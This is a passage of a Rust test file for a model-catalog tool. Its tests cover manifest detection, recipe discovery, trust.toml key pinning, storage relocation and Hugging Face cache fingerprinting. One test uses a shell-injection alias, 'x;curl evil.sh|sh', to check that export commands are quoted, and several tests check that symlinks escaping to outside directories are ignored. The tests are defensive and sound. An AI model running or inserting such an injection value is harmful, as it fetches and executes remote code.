        .node_stats
        .insert("spark-1".into(), (1000, true, None));
    let (consistent, reasons, consensus, _) = analyze_orbit_consistency(&missing_files_row);
    assert!(!consistent);
    assert!(
        reasons
            .iter()
            .any(|r| r.contains("shard file list missing"))
    );
    assert!(consensus.is_none());

    // Sizes that both round to the same GiB label still report exact bytes.
    let base = (84.6_f64 * 1024.0 * 1024.0 * 1024.0).round() as u64;
    let mut same_display_row = OrbitMatrixRow {
        display_name: "model.safetensors".to_owned(),
        parent_model: None,
        per_node: BTreeMap::new(),
        saved_groups: Vec::new(),
        node_stats: BTreeMap::new(),
    };
    same_display_row
        .node_stats
        .insert("spark-0".into(), (base, true, Some("same".into())));
    same_display_row
        .node_stats
        .insert("spark-1".into(), (base + 4096, true, Some("same".into())));
    let (_, reasons, _, _) = analyze_orbit_consistency(&same_display_row);
    let size_reason = reasons
        .iter()
        .find(|r| r.contains("cached byte size differs"))
        .expect("byte size mismatch reason");
    assert!(
        size_reason.contains(&format!("spark-0: 84.6 GiB ({base} B)")),
        "{size_reason}"
    );
    assert!(
        size_reason.contains(&format!("spark-1: 84.6 GiB ({} B)", base + 4096)),
        "{size_reason}"
    );
}

#[test]
fn inspects_diffusion_omni_and_diffusers_core_manifests() {
    let root = std::env::temp_dir().join(format!("chaldea-core-caps-test-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);

    // 1. Pure-diffusion core manifest (zero KV, image_editing, image_outputs).
    let diff_dir = root.join("flux-core");
    fs::create_dir_all(&diff_dir).unwrap();
    fs::write(
        diff_dir.join("manifest.json"),
        r#"{
          "kv_cache": {"layers": 0},
          "image_editing": true,
          "image_outputs": [{"width": 1024, "height": 1024}, {"width": 1280, "height": 720}],
          "graphs": [
            {"operation": "DIFFUSION_ENCODE"},
            {"operation": "DIFFUSION_DENOISE"},
            {"operation": "DIFFUSION_DECODE", "outputs": [{"kind": "IMAGE_RGB_U8"}]}
          ]
        }"#,
    )
    .unwrap();
    let diff = inspect_core_manifest_capabilities(&diff_dir).expect("diffusion caps");
    assert_eq!(diff.modality, "diffusion");
    assert_eq!(diff.source, "manifest.json");
    assert!(diff.zero_kv);
    assert!(diff.image_editing);
    assert_eq!(diff.resolutions, vec!["1024x1024", "1280x720"]);

    // M1: explicit kv_cache.layers > 0 on a diffusion core is respected, not overridden.
    let kv_diff_dir = root.join("kv-diff-core");
    fs::create_dir_all(&kv_diff_dir).unwrap();
    fs::write(
        kv_diff_dir.join("manifest.json"),
        r#"{"kv_cache": {"layers": 32}, "graphs": [{"operation": "DIFFUSION_DECODE"}]}"#,
    )
    .unwrap();
    let kv_diff = inspect_core_manifest_capabilities(&kv_diff_dir).expect("kv diff caps");
    assert_eq!(kv_diff.modality, "diffusion");
    assert!(!kv_diff.zero_kv);

    // 2. Omni core manifest (text + diffusion graphs in rank0/manifest.json).
    let omni_dir = root.join("omni-core");
    fs::create_dir_all(omni_dir.join("rank0")).unwrap();
    fs::write(
        omni_dir.join("rank0/manifest.json"),
        r#"{
          "graphs": [
            {"operation": "PREFILL", "outputs": [{"kind": "TEXT_TOKENS"}]},
            {"operation": "DIFFUSION_DECODE", "outputs": [{"kind": "IMAGE_RGB_U8"}]}
          ],
          "resolutions": ["1024x1024"]
        }"#,
    )
    .unwrap();
    let omni = inspect_core_manifest_capabilities(&omni_dir).expect("omni caps");
    assert_eq!(omni.modality, "omni");
    assert_eq!(omni.source, "rank0/manifest.json");
    assert!(!omni.zero_kv);
    assert_eq!(omni.resolutions, vec!["1024x1024"]);

    // 3. Diffusers pipeline checkpoint (model_index.json) distinguishes image pipelines from generic text pipelines.
    let diffusers_dir = root.join("z-image");
    fs::create_dir_all(&diffusers_dir).unwrap();
    fs::write(
        diffusers_dir.join("model_index.json"),
        r#"{"_class_name": "ZImagePipeline"}"#,
    )
    .unwrap();
    let diffusers = inspect_core_manifest_capabilities(&diffusers_dir).expect("diffusers caps");
    assert_eq!(diffusers.modality, "diffusion");
    assert_eq!(diffusers.source, "model_index.json");
    assert!(diffusers.zero_kv);

    let text_pipe_dir = root.join("text-pipe");
    fs::create_dir_all(&text_pipe_dir).unwrap();
    fs::write(
        text_pipe_dir.join("model_index.json"),
        r#"{"_class_name": "TextPipeline"}"#,
    )
    .unwrap();
    assert!(inspect_core_manifest_capabilities(&text_pipe_dir).is_none());

    // 4. Plain text checkpoint without manifest returns None.
    let plain_dir = root.join("plain");
    fs::create_dir_all(&plain_dir).unwrap();
    fs::write(plain_dir.join("config.json"), r#"{"model_type": "llama"}"#).unwrap();
    assert!(inspect_core_manifest_capabilities(&plain_dir).is_none());

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn discovers_and_classifies_hyperflare_diffusion_and_omni_recipes_and_core_repos() {
    let root =
        std::env::temp_dir().join(format!("chaldea-diff-recipes-test-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    let z_dir = root.join("hyperflare_diffusion_recipes/recipes/z_image_turbo");
    let c_dir = root.join("hyperflare_diffusion_recipes/recipes/cosmos3_super");
    fs::create_dir_all(&z_dir).unwrap();
    fs::create_dir_all(&c_dir).unwrap();

    fs::write(
        z_dir.join("recipe.py"),
        r#"
from hyperflare_diffusion_recipes.parameters import DiffusionResolutionsParameters
_Z_IMAGE_TURBO_STORED_BYTES = 32_832_339_790
_Z_IMAGE_TURBO_DEVICE_BYTES = 32_600_000_000
RECIPE = Recipe(
name="z_image_turbo",
served_model_name="Z-Image-Turbo",
checkpoints=(
    Checkpoint(
        alias="z-image-turbo",
        repository="Tongyi-MAI/Z-Image-Turbo",
        revision="f332072aa78be7aecdf3ee76d5c247082da564a6",
        architecture="ZImageTransformer2DModel",
        stored_bytes=_Z_IMAGE_TURBO_STORED_BYTES,
        device_bytes=_Z_IMAGE_TURBO_DEVICE_BYTES,
    ),
),
context=1024,
page_tokens=0,
ranks=MappingProxyType({1: RankCosts()}),
)
"#,
    )
    .unwrap();

    fs::write(
        c_dir.join("recipe.py"),
        r#"
from hyperflare_diffusion_recipes.parameters import DiffusionResolutionsParameters
PAGE_TOKENS = 64
RECIPE = Recipe(
name="cosmos3_super",
served_model_name="Cosmos3-Super",
checkpoints=(
    Checkpoint(
        alias="cosmos3-super",
        repository="nvidia/Cosmos3-Super",
        revision="73d5746645961a0ec9607123a003bd9c1f8a0282",
        stored_bytes=130_639_603_368,
        device_bytes=72_250_000_000,
    ),
),
context=32768,
page_tokens=PAGE_TOKENS,
ranks=MappingProxyType({1: RankCosts()}),
)
"#,
    )
    .unwrap();

    // Also place an LLM recipe under `hyperflare_recipes/recipes/` to confirm a checkout
    // vendoring both packages discovers every root rather than dropping diffusion recipes.
    let llm_dir = root.join("hyperflare_recipes/recipes/demo_llm");
    fs::create_dir_all(&llm_dir).unwrap();
    fs::write(
        llm_dir.join("recipe.py"),
        r#"
RECIPE = Recipe(
name="demo_llm",
served_model_name="Demo-LLM",
checkpoints=(
    Checkpoint(
        alias="demo-llm",
        repository="org/Demo-LLM",
        revision="1111111111111111111111111111111111111111",
        stored_bytes=1_000_000,
    ),
),
context=8192,
ranks=MappingProxyType({1: RankCosts()}),
)
"#,
    )
    .unwrap();

    let roots = find_recipes_roots(&root);
    assert_eq!(roots.len(), 2);
    assert!(roots.contains(&root.join("hyperflare_recipes/recipes")));
    assert!(roots.contains(&root.join("hyperflare_diffusion_recipes/recipes")));
    let parsed = load_source_local(&root).expect("load both recipe roots");
    assert_eq!(parsed.len(), 3);

    let z = parsed.iter().find(|e| e.alias == "z-image-turbo").unwrap();
    assert_eq!(z.modality.as_deref(), Some("diffusion"));
    assert_eq!(z.stored_bytes, Some(32_832_339_790));
    assert_eq!(z.tp_sizes, vec![1]);
    assert_eq!(
        format_diffusion_export_command(z).as_deref(),
        Some("ignition-diffusion export z-image-turbo --gpus 0")
    );

    let c = parsed.iter().find(|e| e.alias == "cosmos3-super").unwrap();
    assert_eq!(c.modality.as_deref(), Some("omni"));
    assert_eq!(c.tp_sizes, vec![1]);

    // Multi-GPU-only diffusion recipes (like minimax-h3-image with ranks={2,4,8}) do not
    // synthesize a misleading single-host `--gpus 0,1` command, and metacharacters in
    // fork-controlled aliases are shell-quoted.
    let mut multi_gpu = z.clone();
    multi_gpu.alias = "minimax-h3-image".into();
    multi_gpu.tp_sizes = vec![2, 4, 8];
    assert_eq!(format_diffusion_export_command(&multi_gpu), None);

    let mut tricky = z.clone();
    tricky.alias = "x;curl evil.sh|sh".into();
    assert_eq!(
        format_diffusion_export_command(&tricky).as_deref(),
        Some("ignition-diffusion export 'x;curl evil.sh|sh' --gpus 0")
    );

    // Explicit `baseline: Some(true)` marks official sources; an operator fork named
    // `"diffusion"` without `baseline: Some(true)` still diffs against the baseline.
    let diffed = diff_sources(vec![
        ("main".into(), Some(true), vec![]),
        ("diffusion".into(), Some(true), vec![z.clone()]),
        ("my-fork".into(), None, vec![z.clone(), c.clone()]),
    ]);
    assert_eq!(diffed.len(), 2);
    assert_eq!(diffed[0].source_kind, "main");
    assert_eq!(diffed[0].source_name, "diffusion");
    assert_eq!(diffed[1].source_kind, "fork_new");
    assert_eq!(diffed[1].entry.alias, "cosmos3-super");

    let fork_named_diff = diff_sources(vec![
        ("main".into(), Some(true), vec![z.clone()]),
        ("diffusion".into(), None, vec![z.clone(), c.clone()]),
    ]);
    assert_eq!(fork_named_diff.len(), 2);
    assert_eq!(fork_named_diff[1].source_kind, "fork_new");

    // Core repo modality inference: omni outranks generic `diffusers` / `text-to-image` tags.
    assert_eq!(
        infer_core_repo_modality("local-inference-lab/Z-Image-Turbo-FLARE", None, &[]),
        Some("diffusion".into())
    );
    assert_eq!(
        infer_core_repo_modality(
            "local-inference-lab/Cosmos3-Super-FLARE",
            Some("nvidia/Cosmos3-Super"),
            &[
                "diffusers".into(),
                "sglang-diffusion".into(),
                "text-to-image".into(),
            ]
        ),
        Some("omni".into())
    );
    assert_eq!(
        infer_core_repo_modality("org/Custom-FLARE", None, &["text-to-image".into()]),
        Some("diffusion".into())
    );
    assert_eq!(
        infer_core_repo_modality("org/Plain-Diffusers-Wrapper", None, &["diffusers".into()]),
        None
    );
    assert_eq!(
        infer_core_repo_modality(
            "local-inference-lab/DeepSeek-V4.1-Flash-1017-FLARE",
            None,
            &["text-generation".into()]
        ),
        None
    );

    // Recipe-catalog modality join: matching `base_model` overrides tag heuristic, while
    // unrelated cores retain their heuristic modality.
    let modality_index = build_recipe_modality_index(&[
        DiffedEntry {
            entry: c.clone(),
            source_name: "diffusion".into(),
            source_kind: "main",
            overrides_repository: None,
            overrides_revision: None,
        },
        DiffedEntry {
            entry: z.clone(),
            source_name: "diffusion".into(),
            source_kind: "main",
            overrides_repository: None,
            overrides_revision: None,
        },
    ]);
    let mut core_by_base = CoreRepoEntry {
        repository: "local-inference-lab/Mystery-Core-FLARE".into(),
        source_name: "local-inference-lab".into(),
        requested_revision: None,
        base_model: Some("NVIDIA/cosmos3-super".into()),
        license: None,
        last_modified: None,
        likes: 0,
        gated: false,
        tags: vec!["text-to-image".into()],
        modality: Some("diffusion".into()),
        platforms: Vec::new(),
        variants: Vec::new(),
    };
    apply_recipe_modality(&mut core_by_base, &modality_index);
    assert_eq!(core_by_base.modality.as_deref(), Some("omni"));

    let mut core_unmatched = core_by_base.clone();
    core_unmatched.repository = "org/Unrelated-T2I-FLARE".into();
    core_unmatched.base_model = Some("org/Unrelated-T2I".into());
    core_unmatched.modality = Some("diffusion".into());
    apply_recipe_modality(&mut core_unmatched, &modality_index);
    assert_eq!(core_unmatched.modality.as_deref(), Some("diffusion"));

    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn trust_toml_enforces_exact_64hex_and_fails_closed_on_malformed_publisher_json() {
    let fp = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    let fp2 = "1111111111111111111111111111111111111111111111111111111111111111";
    let other_fp = "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";
    let revoked_fp = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    let commit_sha = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    let trust_toml = format!(
        "# namespace = \"revoked-lab\"\n\
         revoked_fingerprints = [\"sha256:{revoked_fp}\"]\n\
         [publishers.trusted_lab]\n\
         name = \"Studio\u{2014}Labs\"\n\
         commit_sha = \"{commit_sha}\"\n\
         namespace = \"trusted-lab\"\n\
         fingerprints = [\"sha256:{fp}\"]\n\
         [publishers.community_dev]\n\
         namespace = \"community-dev\"\n\
         fingerprints = [\"sha256:{fp2}\"]\n\
         [publishers.ns_only]\n\
         namespace = \"ns-only\"\n\
         [publishers.revoked_pub]\n\
         namespace = \"revoked-pub\"\n\
         revoked = true\n\
         fingerprints = [\"sha256:{other_fp}\"]\n\
         [publishers.untrusted_pub]\n\
         namespace = \"untrusted-pub\"\n\
         trusted = false\n\
         fingerprints = [\"sha256:{other_fp}\"]\n"
    );
    // Multi-byte UTF-8 at byte index 7 must never panic (both in trust.toml and publisher.json).
    assert!(normalize_sha256_fingerprint("abcdef\u{2014}").is_none());
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("trusted-lab"),
        Some("abcdef\u{2014}")
    ));
    // Short / 1-char fingerprint, incidental 64-hex non-key fields, and commented namespace must never match.
    assert!(!trust_toml_mentions(&trust_toml, None, Some("a")));
    assert!(!trust_toml_mentions(&trust_toml, None, Some("01234567")));
    assert!(!trust_toml_mentions(&trust_toml, None, Some(commit_sha)));
    assert!(!trust_toml_mentions(&trust_toml, Some("revoked-lab"), None));
    assert!(!trust_toml_mentions(&trust_toml, Some("trusted"), None));
    // Explicit `namespace = "trusted-lab"` must suppress the table slug `"trusted_lab"`.
    assert!(!trust_toml_mentions(&trust_toml, Some("trusted_lab"), None));
    // Revoked / untrusted tables and denylisted keys must never match.
    assert!(!trust_toml_mentions(&trust_toml, None, Some(revoked_fp)));
    assert!(!trust_toml_mentions(&trust_toml, Some("revoked-pub"), None));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("untrusted-pub"),
        None
    ));
    assert!(!trust_toml_mentions(&trust_toml, None, Some(other_fp)));
    // Trusted namespace paired with an untrusted, malformed, or ANOTHER publisher's fingerprint MUST fail closed.
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("trusted-lab"),
        Some(&format!("sha256:{other_fp}"))
    ));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("trusted-lab"),
        Some(&format!("sha256:{fp2}"))
    ));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("community-dev"),
        Some(&format!("sha256:{fp}"))
    ));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("trusted-lab"),
        Some("malformed-fp")
    ));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("other-lab"),
        Some(fp)
    ));
    // Omitting `"fingerprint"` must NOT bypass key pinning for a publisher with pinned keys.
    assert!(!trust_toml_mentions(&trust_toml, Some("trusted-lab"), None));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("community-dev"),
        None
    ));
    // Explicit namespace-only publisher (zero pinned keys) matches only when fingerprint is absent.
    assert!(trust_toml_mentions(&trust_toml, Some("ns-only"), None));
    assert!(!trust_toml_mentions(
        &trust_toml,
        Some("ns-only"),
        Some(other_fp)
    ));
    // Exact 64-hex fingerprint (with or without case-insensitive sha256: prefix) bound to its namespace.
    assert!(trust_toml_mentions(&trust_toml, None, Some(fp)));
    assert!(trust_toml_mentions(
        &trust_toml,
        Some("trusted-lab"),
        Some(&format!("Sha256:{}", fp.to_ascii_uppercase()))
    ));
    assert!(trust_toml_mentions(
        &trust_toml,
        Some("community-dev"),
        Some(fp2)
    ));

    // `[[keys]]` table-array entries and top-level `trusted_keys` preserve key pinning and
    // unscoped fallback for unconfigured namespaces without weakening pinned namespaces.
    let key_table_fp = "2222222222222222222222222222222222222222222222222222222222222222";
    let unscoped_fp = "3333333333333333333333333333333333333333333333333333333333333333";
    let keys_toml = format!(
        "trusted_keys = [\"sha256:{unscoped_fp}\"]\n\
         [[keys]]\n\
         namespace = \"JMNI-Labs\"\n\
         fingerprint = \"sha256:{key_table_fp}\"\n"
    );
    assert!(trust_toml_mentions(
        &keys_toml,
        Some("JMNI-Labs"),
        Some(&format!("sha256:{key_table_fp}"))
    ));
    assert!(!trust_toml_mentions(&keys_toml, Some("JMNI-Labs"), None));
    assert!(!trust_toml_mentions(
        &keys_toml,
        Some("JMNI-Labs"),
        Some(unscoped_fp)
    ));
    assert!(trust_toml_mentions(
        &keys_toml,
        Some("indie-org"),
        Some(unscoped_fp)
    ));
    assert!(!trust_toml_mentions(&keys_toml, Some("indie-org"), None));

    // Flat single-publisher root table preserves key pinning too.
    let flat_toml = format!("namespace = \"flat-lab\"\nfingerprint = \"sha256:{key_table_fp}\"\n");
    assert!(trust_toml_mentions(
        &flat_toml,
        Some("flat-lab"),
        Some(key_table_fp)
    ));
    assert!(!trust_toml_mentions(&flat_toml, Some("flat-lab"), None));

    // Malformed publisher.json on disk must fail closed (`trusted: false, needs_approval: true`).
    let dir = std::env::temp_dir().join(format!("chaldea-trust-failclosed-{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    let cores_dir = dir.join("cores");
    let core_dir = cores_dir.join("corrupt-core");
    fs::create_dir_all(&core_dir).unwrap();
    fs::write(core_dir.join("publisher.json"), "{not valid json").unwrap();
    let mut keys = crate::keys::Keys::open(&dir).unwrap();
    let _ = keys.create("ops").unwrap();
    let mut cfg = crate::config::Config::default();
    cfg.catalog.cores_dir = Some(cores_dir.clone());
    let flare = crate::flare::Flare::cli(cfg.flare.clone(), None, Vec::new());
    let app = Arc::new(App::new(
        cfg,
        flare,
        Arc::new(Store::new()),
        keys,
        None,
        dir.join("state"),
    ));
    let res = inspect_core_trust(&app, &core_dir.display().to_string())
        .await
        .unwrap();
    assert_eq!(res["has_publisher_json"], true);
    assert_eq!(res["trusted"], false);
    assert_eq!(res["needs_approval"], true);
    assert!(res["warning"].as_str().is_some_and(|w| !w.is_empty()));
    let _ = fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn relocate_cold_storage_stages_atomically_and_cleans_up_on_cancel() {
    use std::os::unix::fs::PermissionsExt;

    let root = std::env::temp_dir().join(format!(
        "chaldea-relocate-cold-stage-{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&root);
    let cores_dir = root.join("cores");
    let models_dir = root.join("models");
    let core_dir = cores_dir.join("sample-core");
    fs::create_dir_all(&core_dir).unwrap();
    fs::create_dir_all(&models_dir).unwrap();
    fs::write(core_dir.join("weights.bin"), b"fake-core-bytes").unwrap();

    // Stub `cp` that creates the target staging dir, writes partial data, announces readiness,
    // and blocks so we exercise real mid-copy SIGKILL cancellation + staging cleanup.
    let stub_cp = root.join("stub-cp.sh");
    fs::write(
        &stub_cp,
        "#!/usr/bin/env bash\nset -e\nmkdir -p \"$4\"\nprintf partial > \"$4/weights.bin\"\necho stub-cp-ready\nsleep 30\n",
    )
    .unwrap();
    fs::set_permissions(&stub_cp, fs::Permissions::from_mode(0o755)).unwrap();

    let mut cfg = crate::config::Config {
        flare: PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fake-flare"),
        ..crate::config::Config::default()
    };
    cfg.catalog.cores_dir = Some(cores_dir.clone());
    cfg.catalog.models_dir = models_dir.clone();
    let mut keys = crate::keys::Keys::open(&root).unwrap();
    let _ = keys.create("ops").unwrap();
    let flare = crate::flare::Flare::cli(cfg.flare.clone(), None, Vec::new());
    let app = Arc::new(App::new(
        cfg,
        flare,
        Arc::new(Store::new()),
        keys,
        None,
        root.join("state"),
    ));

    // 1. Mid-copy cancellation of a real spawned stub `cp` must write only into the hidden
    //    `.tmp` staging dir (never `models_dir/sample-core`) and remove that staging dir on
    //    cancel so a subsequent retry succeeds cleanly.
    let (job, cancel_rx) = app
        .catalog
        .downloads
        .begin(
            |cur| format!("download #{} already running", cur.id),
            |id| {
                Ok((
                    DownloadJob {
                        id,
                        state: DownloadState::Running,
                        mode: DownloadMode::Relocate,
                        target: DownloadTarget::Models,
                        repository: "sample-core".into(),
                        revision: "cold_storage".into(),
                        dir_name: "sample-core".into(),
                        target_dir: models_dir.join("sample-core"),
                        target_nodes: Vec::new(),
                        roce_flag: None,
                        roce_proxy: false,
                        transfer_streams: None,
                        source: Some("relocate".into()),
                        warnings: Vec::new(),
                        requested_by: "ops".into(),
                        started_at: now_millis(),
                        finished_at: None,
                        error: None,
                        log: Vec::new(),
                    },
                    None,
                ))
            },
        )
        .unwrap();
    let staging_dir = models_dir.join(format!(".sample-core.chaldea-relocate-{}.tmp", job.id));
    let task = tokio::spawn(run_relocate_job(
        app.clone(),
        job.clone(),
        RelocateTaskPlan::ColdStorage {
            src: core_dir.clone(),
            dest: models_dir.join("sample-core"),
            dir_name: "sample-core".into(),
            delete_source: false,
            cp_bin: stub_cp.clone(),
        },
        cancel_rx,
    ));
    let ready_deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    loop {
        let (cur, _) = app.catalog.download_snapshot();
        if cur
            .as_ref()
            .is_some_and(|j| j.log.iter().any(|l| l.contains("stub-cp-ready")))
        {
            break;
        }
        assert!(
            tokio::time::Instant::now() < ready_deadline,
            "stub cp never signaled readiness"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    // While cp is in flight: staging dir exists with partial data, final dest does NOT.
    assert!(staging_dir.join("weights.bin").is_file());
    assert!(!models_dir.join("sample-core").exists());

    app.catalog.cancel_download("ops").unwrap();
    task.await.unwrap();

    let (cur, _) = app.catalog.download_snapshot();
    assert_eq!(cur.unwrap().state, DownloadState::Cancelled);
    assert!(!models_dir.join("sample-core").exists());
    assert!(
        fs::read_dir(&models_dir).unwrap().next().is_none(),
        "staging dir must be removed after mid-copy cancellation"
    );

    // 2. Prime `app.cores()` cache, then run a real cold-storage relocate (`delete_source: true`)
    //    and verify atomic commit, source removal, zero leftover `.tmp` entries, and core-cache
    //    invalidation.
    let _ = app.cores().await.unwrap();
    assert!(app.cores_cache_is_populated().await);

    let outcome = relocate_local_core(
        &app,
        "ops",
        RelocateCoreRequest {
            dir_name: "sample-core".into(),
            destination: "cold_storage".into(),
            target_node: None,
            delete_source: true,
            dry_run: false,
        },
    )
    .await
    .unwrap();
    let job_id = match outcome {
        RelocateOutcome::Started { job, .. } => job.id,
        other => panic!("expected Started outcome, got {other:?}"),
    };
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    loop {
        let (cur, _) = app.catalog.download_snapshot();
        if let Some(j) = cur
            && j.id == job_id
            && j.state != DownloadState::Running
        {
            assert_eq!(j.state, DownloadState::Succeeded, "err: {:?}", j.error);
            break;
        }
        assert!(tokio::time::Instant::now() < deadline, "relocate timed out");
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    assert!(models_dir.join("sample-core/weights.bin").is_file());
    assert!(!core_dir.exists(), "source dir should be deleted");
    assert!(
        !app.cores_cache_is_populated().await,
        "app.cores cache must be invalidated after cold-storage relocate"
    );
    let entries: Vec<String> = fs::read_dir(&models_dir)
        .unwrap()
        .filter_map(|e| e.ok().and_then(|e| e.file_name().into_string().ok()))
        .collect();
    assert_eq!(entries, vec!["sample-core"]);

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn hf_hub_cache_layout_fingerprints_snapshots_and_skips_internal_dirs() {
    use std::os::unix::fs::symlink;

    let root = std::env::temp_dir().join(format!(
        "chaldea-hf-hub-fp-test-{}-{}",
        std::process::id(),
        now_millis()
    ));
    let _ = fs::remove_dir_all(&root);
    let outside = root.join("outside.safetensors");
    let models_dir = root.join("models");
    let top_blobs = models_dir.join("blobs");
    let repo_dir = models_dir.join("models--org--demo-model");
    let repo_blobs = repo_dir.join("blobs");
    let snap_dir = repo_dir.join("snapshots/abcdef123456");
    let refs_dir = repo_dir.join("refs");
    fs::create_dir_all(&top_blobs).unwrap();
    fs::create_dir_all(&repo_blobs).unwrap();
    fs::create_dir_all(&snap_dir).unwrap();
    fs::create_dir_all(&refs_dir).unwrap();

    fs::write(&outside, b"outside-secret-weights").unwrap();
    fs::write(top_blobs.join("sharedblob"), b"0123456789").unwrap();
    let cfg_blob = repo_blobs.join("cfgblob");
    let wt_blob = repo_blobs.join("wtblob");
    fs::write(&cfg_blob, br#"{"model_type":"demo"}"#).unwrap();
    fs::write(&wt_blob, b"safetensors-payload-bytes").unwrap();
    fs::write(refs_dir.join("main"), "abcdef123456\n").unwrap();

    symlink("../../blobs/cfgblob", snap_dir.join("config.json")).unwrap();
    symlink("../../blobs/wtblob", snap_dir.join("model.safetensors")).unwrap();
    // Escaping symlink outside cache root must be ignored.
    symlink(&outside, snap_dir.join("escaped.safetensors")).unwrap();

    // `scan_local_dirs` must skip internal `blobs` directory while discovering `models--*`.
    let dirs = scan_local_dirs(&models_dir);
    let names: Vec<&str> = dirs.iter().map(|d| d.dir_name.as_str()).collect();
    assert_eq!(names, vec!["models--org--demo-model"]);

    let fp = compute_dir_fingerprint(&repo_dir);
    assert!(
        !fp.incomplete,
        "HF Hub snapshot should be complete: {:?}",
        fp.incomplete_reasons
    );
    assert_eq!(fp.weight_files, 1, "only contained weight symlink counted");
    assert_eq!(fp.metadata_files, 1);
    assert!(fp.fingerprint.is_some());
    assert!(fp.shard_fingerprint.is_some());

    // An `.incomplete` blob inside `blobs/` must still flag the HF repo incomplete.
    fs::write(repo_blobs.join("partial.incomplete"), b"half").unwrap();
    let fp_partial = compute_dir_fingerprint(&repo_dir);
    assert!(fp_partial.incomplete);
    assert!(
        fp_partial
            .incomplete_reasons
            .iter()
            .any(|r| r.contains("partial/incomplete"))
    );

    // `classify_local_dir` must classify HF Hub cached directories using their verified snapshot.
    let hf_entry = &dirs[0];
    let (kind, promotable) = super::inventory::classify_local_dir(hf_entry, false);
    assert_eq!(kind, "ignition_checkpoint");
    assert!(promotable.is_none());
    let (core_kind, core_promotable) = super::inventory::classify_local_dir(hf_entry, true);
    assert_eq!(core_kind, "flare_core");
    assert!(
        core_promotable
            .as_deref()
            .is_some_and(|p| p.ends_with("model.safetensors"))
    );

    // Escaping symlink for `snapshots/` or `snapshots/<rev>` or `refs/main` must NOT be followed.
    let outside_dir = root.join("outside-secret-dir");
    fs::create_dir_all(&outside_dir).unwrap();
    fs::write(outside_dir.join("config.json"), br#"{"secret":true}"#).unwrap();
    fs::write(outside_dir.join("secret.safetensors"), b"secret-bytes").unwrap();

    let evil_repo = models_dir.join("models--org--evil-snap");
    fs::create_dir_all(evil_repo.join("snapshots")).unwrap();
    fs::create_dir_all(evil_repo.join("refs")).unwrap();
    symlink(&outside_dir, evil_repo.join("snapshots/evilrev")).unwrap();
    fs::write(evil_repo.join("refs/main"), "evilrev\n").unwrap();
    let fp_evil = compute_dir_fingerprint(&evil_repo);
    assert_eq!(
        fp_evil.weight_files, 0,
        "symlinked snapshot subdir outside repo must not be walked"
    );
    assert_eq!(fp_evil.metadata_files, 0);

    let evil_snaps_dir = models_dir.join("models--org--evil-snaps-root");
    fs::create_dir_all(&evil_snaps_dir).unwrap();
    symlink(&outside_dir, evil_snaps_dir.join("snapshots")).unwrap();
    let fp_evil_root = compute_dir_fingerprint(&evil_snaps_dir);
    assert_eq!(fp_evil_root.weight_files, 0);
    assert_eq!(fp_evil_root.metadata_files, 0);

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn large_index_json_and_hf_cache_noise_do_not_trigger_false_incomplete_or_truncated() {
    let root = std::env::temp_dir().join(format!(
        "chaldea-fp-moe-{}-{}",
        std::process::id(),
        now_millis()
    ));
    let _ = fs::remove_dir_all(&root);
    let dir = root.join("moe-model");
    fs::create_dir_all(&dir).unwrap();
    // Index.json above the 2 MiB general metadata cap must not be flagged.
    let shard = "model-00001-of-00002.safetensors";
    fs::write(
        dir.join("model-00001-of-00002.safetensors"),
        vec![1u8; 4096],
    )
    .unwrap();
    fs::write(
        dir.join("model-00002-of-00002.safetensors"),
        vec![2u8; 4096],
    )
    .unwrap();
    // Pad metadata to ~3 MiB with an inert value plus valid shard map entries.
    let repeat = "x".repeat(3 * 1024 * 1024);
    let index = format!(
        r#"{{"metadata":{{"pad":"{repeat}"}},"weight_map":{{"a":"{shard}","b":"model-00002-of-00002.safetensors"}}}}"#
    );
    fs::write(dir.join("model.safetensors.index.json"), &index).unwrap();
    let fp = compute_dir_fingerprint(&dir);
    assert!(
        !fp.incomplete,
        "3 MiB index.json must be accepted: {:?}",
        fp.incomplete_reasons
    );
    assert!(fp.fingerprint.is_some());

    // A >32 MiB NVFP4 MoE index with valid shard references is stream-hashed in full rather
    // than rejected by a metadata size cap.
    let huge_dir = root.join("huge-index");
    fs::create_dir_all(&huge_dir).unwrap();
    fs::write(huge_dir.join("model.safetensors"), vec![1u8; 4096]).unwrap();
    let mut huge = String::from(r#"{"metadata":{"pad":""#);
    huge.push_str(&"y".repeat(34 * 1024 * 1024));
    huge.push_str(r#""},"weight_map":{"a":"model.safetensors"}}"#);
    fs::write(huge_dir.join("model.safetensors.index.json"), &huge).unwrap();
    let fp_huge = compute_dir_fingerprint(&huge_dir);
    assert!(
        !fp_huge.incomplete,
        "34 MiB index.json must be streamed, not flagged incomplete: {:?}",
        fp_huge.incomplete_reasons
    );
    assert!(fp_huge.fingerprint.is_some());

    // The full index content is part of the fingerprint, including padded metadata.
    let changed = huge.replacen("pad\":\"y", "pad\":\"z", 1);
    fs::write(huge_dir.join("model.safetensors.index.json"), &changed).unwrap();
    let fp_huge_changed = compute_dir_fingerprint(&huge_dir);
    assert!(!fp_huge_changed.incomplete);
    assert!(
        fp_huge.fingerprint != fp_huge_changed.fingerprint,
        "changing the index content must change the fingerprint"
    );
